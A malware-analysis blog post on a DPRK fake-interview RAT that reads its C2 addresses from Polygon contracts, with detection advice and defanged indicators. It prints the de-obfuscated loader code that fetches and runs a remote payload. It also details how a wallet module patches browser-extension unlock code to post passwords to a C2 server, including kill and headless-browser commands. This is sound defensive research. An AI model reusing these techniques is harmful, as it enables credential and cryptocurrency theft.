---
title: "One wallet, six contracts: the Polygon address book behind a DPRK fake-interview RAT"
date: 2026-12-04
draft: false
slug: "ottercandy-polygon-address-book"
description: "The October 2026 fake-interview chain reads its C2 from a Polygon contract. It isn't the only one: one wallet paid for five identical contracts deployed within 37 seconds, labelled team1, team2, team3, team9 and team10, and a sixth serves the native collector. Their logs are the C2 history of every team since September. The same chain ships a module that rewrites MetaMask, Rabby, Trust, Phantom and TronLink inside Chrome's service worker cache so that every unlock posts the password."
tldr: "The loader's contract `0x1a9700E5…6CB5` is one of five deployed between 13:35:09 and 13:35:46 UTC on 17 September 2026 by five fresh wallets that one wallet had paid 0.9 POL each about ten minutes earlier. Each holds the C2 of one team, under the hex key the malware uses and a label (`team1`, `team2`, `team3`, `team9`, `team10`). A sixth contract, deployed from a wallet team9's deployer paid, tells the native collector PrintHost.exe where to upload. The 43 writes give 14 C2 addresses; ThreatFox has the six that were live in October, not the other eight. The wallet module patches the extension's script in `Service Worker/ScriptCache`, fixes the cache checksums and the service worker database, and relaunches the browser with its tabs restored."
iocs: "/iocs/ottercandy-polygon-address-book.csv"
---

> **Correction, 17 December 2026.** The five team contracts, the wallet that paid for them, their labels, their C2 history up to 20 October and the sixth contract read by the collector were published on 29 October by [Newton Paul, "DPRK's Contagious Interview Meets ErrTraffic"](https://newtonpaul.com/blog/dprk-contagious-interview-polygon-loader/), five weeks before this post. I missed it, and the post below wrongly says I couldn't find them published. That part of the work is his. What this post adds on top is listed below, corrected.

On 21 October 2026 someone captured a full fake-interview infection chain, uploaded every stage to MalwareBazaar, reported the servers to ThreatFox, and opened Sigma, YARA and Elastic rules for it the same evening. The loader in that chain doesn't carry its C2. It asks a Polygon contract.

That contract turned out to have five siblings. They were deployed within 37 seconds of each other by wallets one funder paid in the same two minutes, and each one holds the server of a different "team". Because every write to them is a permanent, dated log entry, together they are the C2 history of the whole operation since September, including teams whose loaders I have never seen.

What was already public, and whose it is:

- The chain itself, the samples, the C2 addresses then live and the detection rules are from the analyst who captured it on 21 October: MalwareBazaar and ThreatFox submissions as `popkir`, [elastic/detection-rules#7053](https://github.com/elastic/detection-rules/issues/7053), [SigmaHQ/sigma#6500](https://github.com/SigmaHQ/sigma/pull/6500) and [Neo23x0/signature-base#428](https://github.com/Neo23x0/signature-base/pull/428). The issue names the Polygon contract lookup and the RPC list.
- [Newton Paul, "DPRK's Contagious Interview Meets ErrTraffic"](https://newtonpaul.com/blog/dprk-contagious-interview-polygon-loader/) (29 October 2026) found the five team contracts, the funding wallet and the collector contract, listed every C2 the contracts had held until 20 October, and tied the loader to ErrTraffic ClickFix overlays on compromised WordPress sites.
- RST Cloud, [An Undocumented OtterCookie-Lineage Build and Its Invisible C2 Fleet](https://www.rstcloud.com/an-undocumented-ottercookie-lineage-build-and-its-invisible-c2-fleet/) (15 August 2026), took apart an earlier build of the same RAT (version 1.2.2, client 102) from the same `~/.vs_cache` loader chain, with its three-port Express C2 and the fleet behind it. ThreatFox files this family as OtterCandy; RST argues, fairly, that it is a lineage call rather than a clean family.

What this post adds:

- the write history past Newton Paul's cut-off: team9 moving onto team1's old server on 3 November and the 56-second team2 mix-up on 6 November, and the eight earlier C2 addresses, which weren't on ThreatFox, reported there;
- the native collector, PrintHost.exe, taken apart;
- how the wallet module patches five wallet extensions inside Chrome's and Brave's service worker cache, and how it gets around macOS privacy controls by having the browser do the reads and writes;
- what changed in the RAT between RST's 1.2.2 and the 1.5.5 in this chain;
- a [live view](/deaddrops/) of all six contracts, read from Polygon several times a day.

## How it was analysed

Nothing was run. The samples are the ten files tagged on MalwareBazaar on 21 October. The JavaScript was parsed and rewritten as a syntax tree; the only code evaluated was my own arithmetic interpreter for the obfuscator's rotation checksum, as in the [PolinRider posts](/2026/polinrider-tron-to-nullreceiver/). PrintHost.exe and the DLL were read as strings and PE headers. Everything on chain came from public Polygon RPC nodes. No address in this post was contacted.

## The chain, briefly

`stage1_rising-vercel.js` is named after the Vercel host it came from. It writes `~/.vs_cache/main.js`, a `package.json` pinning `axios`, `better-sqlite3`, `node-machine-id` and `socket.io-client` (plus `@primno/dpapi` and `koffi` on Windows), and a `source` file holding the value of a `--source` argument, a campaign tag. It runs `npm install` with the npm that ships next to the running `node`, then starts `main.js` detached, through `wscript.exe` and `main.vbs` on Windows.

`main.js` is the resolver. In full, minus the obfuscation:

```js
const CONTRACT = "0x1a9700E5D74f64429594dF53EFCb6bc8c3936CB5",
  KEY = "61d64ce104c85a222cf9006b3087965",
  SESSION = "b5b0cb4cae71351b",
  FALLBACK = "https://kkhf7a.s.gy/b5b0cb4cae71351b",
  GET = "0x8eaa6ac0",
  RPCS = [
    "https://summer-bitter-slug.matic.quiknode.pro/<token>/",
    "https://polygon-bor.publicnode.com",
    "https://1rpc.io/matic",
    "https://polygon.drpc.org",
    "https://gateway.tenderly.co/public/polygon",
  ];
// eth_call get(bytes32(KEY)) on each RPC in turn, decode the returned
// string, then GET <url>/session/<SESSION> and run the JSON's "sessions"
// field with new Function(). If no RPC answers, do the same with FALLBACK.
```

The first RPC is a paid QuickNode endpoint with the operator's token in the path. The fallback is a Switchy short link on `s.gy`, the same shortener RST saw in August pointing to `66.235.168[.]14:5000`, which is also the first value this contract ever held.

What comes back is the RAT, version 1.5.5, client 309. It repeats the contract lookup itself and then asks the C2 for `/client-endpoints`, so the RAT also follows the contract when the server moves.

## The contract

The bytecode is 1,429 bytes and does three things. `set(bytes32,string)` stores a string under a key and emits `UrlSet(bytes32 indexed key, string url)`; `get(bytes32)` returns it; ownership is the usual `Ownable`. Keys are not hashed, they are ASCII padded with zeros, so the logs show them in clear.

Writes usually come in pairs a few seconds apart: first the 31-character hex key the malware uses, then a label with the same URL. On this contract the label is `team3`.

## Five contracts in 37 seconds

The deployer, `0xe9b2bb01…732a`, had never sent a transaction before it created the contract. It had received 0.9 POL nine minutes earlier from `0x62306bba…cb41`, which in the same two minutes sent 0.9 POL to four other new wallets. All five deployed the same bytecode, one every nine seconds:

| Deployed (UTC, 17 Sep 2026) | Contract | Label | Deployer, paid 0.9 POL at |
| --- | --- | --- | --- |
| 13:35:09 | `0x4917f0f44be927e6e8b5e4c904a9dd98bfae8b76` | `team1` | `0x8c6dbd55…bca6`, 13:25 |
| 13:35:19 | `0x5c00998365a57cd53ab5ea2963689a158dff6301` | `team2` | `0xa3c15647…a5e7`, 13:26 |
| 13:35:28 | `0x1a9700e5d74f64429594df53efcb6bc8c3936cb5` | `team3` | `0xe9b2bb01…732a`, 13:26 |
| 13:35:37 | `0x05a071fcccb797cff4eedce28d0ae9c01444dc1a` | `team9` | `0x3f2e269d…9cbc`, 13:27 |
| 13:35:46 | `0xf4da4843ded8e82f3e7bd25290f4445000a4c4dd` | `team10` | `0x85b3b994…1547`, 13:27 |

The first writes followed two minutes later in the same order, `team1` at 13:37:07 to `team10` at 13:38:28. The funder itself had been topped up with 5.08 POL on 10 September. Its incoming history also has zero-value transfers from addresses that copy the first and last characters of the deployers; that is address-poisoning spam aimed at whoever owns the wallet, not part of the operation.

Team numbers go up to at least 10, so there are teams this wallet didn't pay for. Each team has its own hex key. Only team3's appears in a public sample I know of; a loader carrying `b9f494d3657202f17485afe7292e2aa`, `05052f0c4d6b1c798f3256b331692e6`, `883d2e9b94c10faf42a505c6c279d6d` or `239b398e46344a434af8b4d6387c2cb` belongs to team1, team2, team9 or team10.

## The sixth contract and the collector

The RAT's `/download-collector` returns PrintHost.exe, client version 1.0.5, a native C++ program that installs itself under `%LOCALAPPDATA%\Microsoft\Windows\PrintHost\{GUID}`, starts from the user's Run key (`PrintSpoolHost`), logs keystrokes through raw input and the clipboard, and uploads them with browser history and downloads from Chrome and Firefox, screenshots and the output of commands its server sends. Its manifest calls it `Harborline.PrintHost`. It also resolves its server on Polygon, but from a different contract: `0xb5a3db644aad5124b17bf96c3782d5d7623b89fd`, key `collector`. The contract address, the key and the token it sends in `X-Collector-Token` are defaults that `--contract`, `--team` and `--token` override, so the binary is built to serve any team.

That contract has its own trail. At 09:59 and 10:00 UTC on 25 September, team9's deployer `0x3f2e269d…9cbc` sent 0.05 and 0.25 POL to a new wallet, `0xb8c9ea11…27dd`, which deployed the same bytecode and wrote its first `collector` URL at 10:00:27. PrintHost.exe's PE header says it was linked at 10:08:57 the same morning, eight and a half minutes later.

## What the contracts say

43 writes. Collapsed to one line per change, with the hex key and the label always agreeing:

| From (UTC) | team1 | team2 | team3 | team9 | team10 | collector |
| --- | --- | --- | --- | --- | --- | --- |
| 17 Sep 13:37 | `13.140.43[.]225` | `45.59.163[.]43` | `66.235.168[.]14` | `82.158.192[.]152` | `165.140.86[.]57` | |
| 18 Sep 07:02 | (same value, key only) | `13.140.40[.]133` | `13.140.40[.]208` | | | |
| 19 Sep 15:28 | | | `13.140.40[.]214` | | | |
| 23 Sep 15:08 | | | | | `147.93.2[.]250` | |
| 25 Sep 10:00 | | | | | | `66.235.168[.]152:7200` |
| 25 Sep 11:17 | | | | | | `150.241.203[.]68:7200` |
| 28 Sep 09:28 | | | `80.190.73[.]17` | | | |
| 30 Sep 10:02 | | | | | | `66.235.168[.]152:7200` |
| 3 Oct 02:29 | | | | | | `150.241.203[.]68:7200` |
| 20 Oct 01:37 | `13.140.228[.]125` | | | | | |
| 3 Nov 19:08 | | | | `13.140.43[.]225` | | |
| 6 Nov 23:53 | `13.140.43[.]237` | `13.140.43[.]237`, then back to `13.140.40[.]133` at 23:54:42 | | | | |

The team panels are all on port 5000. Read top to bottom, three things stand out.

**One person updates every team.** On 18 September team1, team2 and team3 were rewritten within six minutes, team2 and team3 twice each, about four minutes apart. On 6 November team2 was set to `13.140.43[.]237` at 23:53:46, team1 to the same address 27 seconds later, and team2 put back to `13.140.40[.]133` at 23:54:42. For 56 seconds, team2's loaders would have been sent to team1's new server. That looks like a value pasted into the wrong contract and corrected.

**Teams share servers.** `13.140.43[.]225` was team1's panel from 17 September until 20 October, and has been team9's since 3 November. The keylogger agents team3's server hands out (`/download-win-key` and the macOS and Linux versions) default to `http://13.140.228[.]125:5056`, team1's server since 20 October, and only reach team3's because the RAT passes `SERVER_URL` when it starts them. The builds are shared; the label on the contract is closer to a customer than to a separate crew.

**The fleet carries over from August.** team3 started on `66.235.168[.]14`, the panel RST Cloud described in August, and the collector on `66.235.168[.]152` in the same /24. team10's first address, `165.140.86[.]57`, is next to RST's `165.140.86[.]58`.

Six of the fourteen addresses were already on ThreatFox from the 21 and 22 October submissions, and they are exactly the six values the contracts held on those days, so whoever filed them may well have read the contracts too. Newton Paul had already listed all of them from the contracts on 29 October. The other eight, the earlier values and the two November ones, are not on ThreatFox or URLhaus; one of them, `66.235.168[.]14`, is in RST's August post. They are reported now.

## The wallet module

The RAT's `ss_mmc` command fetches `/api/mmc/mco/309` and runs it as `mmc-mco-309.js`. Unlike everything else in the chain it isn't obfuscated, and it's the most careful piece of the set. The RAT already copies the wallets' encrypted vaults; this module gets the password for them, by patching the wallet extension in place so that the next unlock sends it.

It works on Chrome and Brave, on Windows, macOS and Linux, and on five extensions: MetaMask, Rabby, Trust Wallet, Phantom and TronLink. A Manifest V3 extension's background code runs as a service worker, and Chromium keeps the service worker's script in the profile, under `Service Worker/ScriptCache`, in its disk cache format. That copy is what runs. The module:

1. Lists every profile and, in each, the cache entries (`*_0` files) that contain the extension's unlock code.
2. Parses the Chromium simple-cache entry: a 24-byte header, the key, the stream, and the end-of-file record identified by the magic `0xf4fa6f45970d41d8`, which carries the stream's CRC32 and size. If the stream is deflated it inflates it.
3. Rewrites the unlock function. Each extension has its own pattern, with looser fallbacks for builds where minification renamed things: MetaMask's `submitPasswordOrEncryptionKey` and `_loginUser`, Rabby's `submitPassword`, Trust's `handle()` guarded by `unlockThrottle`, Phantom's unlock and verify handlers, TronLink's `checkData`, which hashes the password with the salt `<trlk>`. The injected code is a single `fetch` that posts `{t, p, uid, host, bt, browser, extID, profile, …}` to `http://80.190.73[.]17:5000/api/mmc/report`, `p` being the password, and then lets the original function carry on.
4. Recomputes the CRC32 and size in the end-of-file record, keeps the original as `<entry>.mmc.bak`, and deletes the entry's `_1` file, V8's compiled code for the old script. (The macOS path below leaves `_1` alone, with a comment saying V8 recompiles when the source no longer matches.)
5. Opens the service worker database (`Service Worker/Database`, LevelDB) with `classic-level`, downloaded from the C2 or installed from npm on the spot, and rewrites the resource records that carry the script's size and SHA-256 with the new ones. The registration's total size under the `REG:` keys is bumped by the difference. The file also has a hand-written LevelDB log writer with masked CRC32C that nothing calls, an earlier attempt by the look of it.
6. Kills the browser before writing (`taskkill /F /IM chrome.exe /T`, `killall -9`, `pkill`), sets `exit_type` to `Normal` and `exited_cleanly` to `true` in the profile's `Preferences`, and starts it again with `--restore-last-session --hide-crash-restore-bubble`. The user sees the browser blink and their tabs come back.

Then it stays. A watch loop polls every 12 seconds, holds a lock in `~/.vs_cache/vs.sid` and a flag in `vs.idx`, and when an extension update replaces a patched entry it waits for the browser to close and patches the new one. Every step is reported to `/api/mmc/progress` and logged to `~/.vs_cache/mmc.log`, with a 15-second heartbeat.

### macOS: let the browser do it

Recent macOS versions stop a process like `node` from reading another app's data folder. The module's own comment calls this "macOS 27 TCC". Its answer is to have the browser, which does have access to its own folder, do the reading and writing:

- it starts a second, headless copy of the browser with `open -g -n -a "Google Chrome" --args --user-data-dir=/tmp/mmc-cdp-chrome-<timestamp> --remote-debugging-port=19221 --headless=new --allow-file-access-from-files` (Brave on port 19222, with `--disable-web-security`);
- through the DevTools protocol it makes a page `fetch()` `file://` URLs in the real profile, which copies `ScriptCache`, `Database`, the session files and the extension sources into a mirror under `/tmp`;
- it patches the mirror as above;
- it writes the files back by pointing `Page.setDownloadBehavior` at the real directory and clicking a `data:` link named after each file.

The real browser is closed only for that last step.

## The RAT, 1.2.2 to 1.5.5

Against RST's description of 1.2.2, the 1.5.5 build keeps the same layout (`~/.vs_cache`, the `ss_` commands, the three ports, the same persistence names) and adds:

- the Polygon lookup and `/client-endpoints`, so the C2 can move without new builds;
- `ss_nsm`, which downloads a portable NetSupport Manager client (`/download-nsm`, licence `NSM1234`) into `AppData\Local\Microsoft\Windows\SettingSync\Caches\{GUID}\Win32\ResCache` and writes the gateway address and GSK it is given into `client32.ini`; the RAT's own name for it is "Take PC";
- `ss_cam_list`, `ss_cam_start` and `ss_cam_stop`, through PowerShell scripts from `/download-cam-list` and `/download-cam-grab`;
- `ss_avc`, an antivirus inventory;
- `ss_mmc`, above, and the PrintHost collector, both new;
- Chromium App-Bound Encryption: a C# helper compiled on the fly by PowerShell starts the browser with `--no-startup-window` and injects `abe_payload.dll` into it; the DLL asks the browser's elevation service (Chrome's `708860E0-F641-4611-8895-7D867DD3675B` or Edge's `1FCBE96C-1697-43AF-9140-2897C7C69767`) to decrypt the key and writes the 32 bytes to the path in `ABE_OUT`;
- Coinbase Wallet's IndexedDB (`hnfanknocfeofbddgcijnmhnfnkdnaad`), next to the extensions' `Local Extension Settings` folders it already took.

## Watching it

`prowl deaddrop -config ottercandy` ([v0.3.0](https://github.com/n4uu/prowl/releases/tag/v0.3.0)) replays every `UrlSet` the six contracts emitted, checks the result against what `get()` returns now, and reads the three operator wallets' nonces, so a new deployment or funding round shows up as a number going up. It only talks to public Polygon nodes. The [live page](/deaddrops/) now includes it, and the full write history is a [CSV](/iocs/ottercandy-resolvers-live.csv) rebuilt with every build, several times a day.

For defenders:

- **On the chain.** A `get()` on any of the six contracts says where that team's loaders go right now. A new hex key, contract or funding from the wallets above is the earliest warning there is.
- **On the host.** `.mmc.bak` files next to the entries in `Service Worker/ScriptCache`, and the string `/api/mmc/report` inside those entries, mean a wallet was patched; so does `~/.vs_cache/mmc.log`. A headless browser started with `--remote-debugging-port` and a `--user-data-dir` under `/tmp/mmc-cdp-` on macOS has no business on a developer's laptop. Treat any wallet password typed on a machine like that as known to the operator: move the funds from a clean device, then remove and reinstall the extension.
- **On the wire.** The panels speak plain HTTP on 5000 and 5056, the collector on 7200 with an `X-Collector-Token` header, and the wallet hook is a JSON `POST` to `/api/mmc/report`. The lookup itself is an HTTPS `eth_call` whose `data` starts with `0x8eaa6ac0`, visible only to whatever can see inside TLS, but the first node tried is the operator's own, and its name, `summer-bitter-slug.matic.quiknode[.]pro`, shows up in DNS and in the TLS SNI.

The rules for the delivered files are in the 21 October pull requests linked at the top. [crumble](https://github.com/n4uu/crumble#detection-rules) adds rules for what the wallet module leaves behind and for the traffic: a YARA rule for patched `ScriptCache` entries, Sigma for the `.mmc.bak` and `.mmc_bak` backups, the macOS bridge and the relaunch, and Suricata for the hook's `POST`, the module's progress beacon, PrintHost.exe and the QuickNode name. They are tested on synthetic cache entries and captures, not on a patched profile.

## Indicators

| Indicator | Role |
| --- | --- |
| `0x4917f0f44be927e6e8b5e4c904a9dd98bfae8b76`, `0x5c00998365a57cd53ab5ea2963689a158dff6301`, `0x1a9700e5d74f64429594df53efcb6bc8c3936cb5`, `0x05a071fcccb797cff4eedce28d0ae9c01444dc1a`, `0xf4da4843ded8e82f3e7bd25290f4445000a4c4dd` (Polygon) | C2 resolvers for team1, team2, team3, team9, team10 |
| `0xb5a3db644aad5124b17bf96c3782d5d7623b89fd` (Polygon) | collector resolver, read by PrintHost.exe |
| `0x62306bbaac0508d3be1647adeadc74ca43cacb41` (Polygon) | paid the five team deployers |
| `0x3f2e269d81d34b6bde3962db61806dc003129cbc`, `0xb8c9ea1136c4ddc8bd96b1f6674c1469546e27dd` (Polygon) | team9 deployer; paid the collector deployer, which owns the collector contract |
| `80.190.73[.]17`, `13.140.43[.]237`, `13.140.40[.]133`, `13.140.43[.]225`, `147.93.2[.]250` | current panels (port 5000) of team3, team1, team2, team9, team10 |
| `150.241.203[.]68:7200` | current collector |
| `13.140.228[.]125` | team1 from 20 October to 6 November; default server in the keylogger agents (5056) |
| `66.235.168[.]152`, `13.140.40[.]208`, `13.140.40[.]214`, `45.59.163[.]43`, `82.158.192[.]152`, `165.140.86[.]57`, `66.235.168[.]14` | earlier values |
| `31.220.98[.]95:3011` | bulk upload server in the 1.5.5 RAT |
| `hxxps://kkhf7a.s[.]gy/b5b0cb4cae71351b` | loader fallback |
| `0Sq7K3M7XX6H6L5okChXUbPr-iTQAZdg38ptPFtHJ3I` | PrintHost.exe default `X-Collector-Token` |

Every write with its block and transaction, the deployers, the hex keys and the sample hashes are in the [CSV](/iocs/ottercandy-polygon-address-book.csv).

## Sources

- [Newton Paul, "DPRK's Contagious Interview Meets ErrTraffic"](https://newtonpaul.com/blog/dprk-contagious-interview-polygon-loader/) (29 October 2026)
- The 21 October captures: MalwareBazaar and ThreatFox (`popkir`), [elastic/detection-rules#7053](https://github.com/elastic/detection-rules/issues/7053), [SigmaHQ/sigma#6500](https://github.com/SigmaHQ/sigma/pull/6500), [Neo23x0/signature-base#428](https://github.com/Neo23x0/signature-base/pull/428)
- RST Cloud, [An Undocumented OtterCookie-Lineage Build and Its Invisible C2 Fleet](https://www.rstcloud.com/an-undocumented-ottercookie-lineage-build-and-its-invisible-c2-fleet/) (15 August 2026)
- NTT Security, [OtterCandy, malware used by WaterPlum](https://jp.security.ntt/insights_resources/tech_blog/ottercandy_malware_e/) (15 October 2025)
- Google Threat Intelligence, [DPRK adopts EtherHiding](https://cloud.google.com/blog/topics/threat-intelligence/dprk-adopts-etherhiding), for the technique in general
- Polygon logs and state through the public Tenderly, publicnode, 1RPC and dRPC nodes
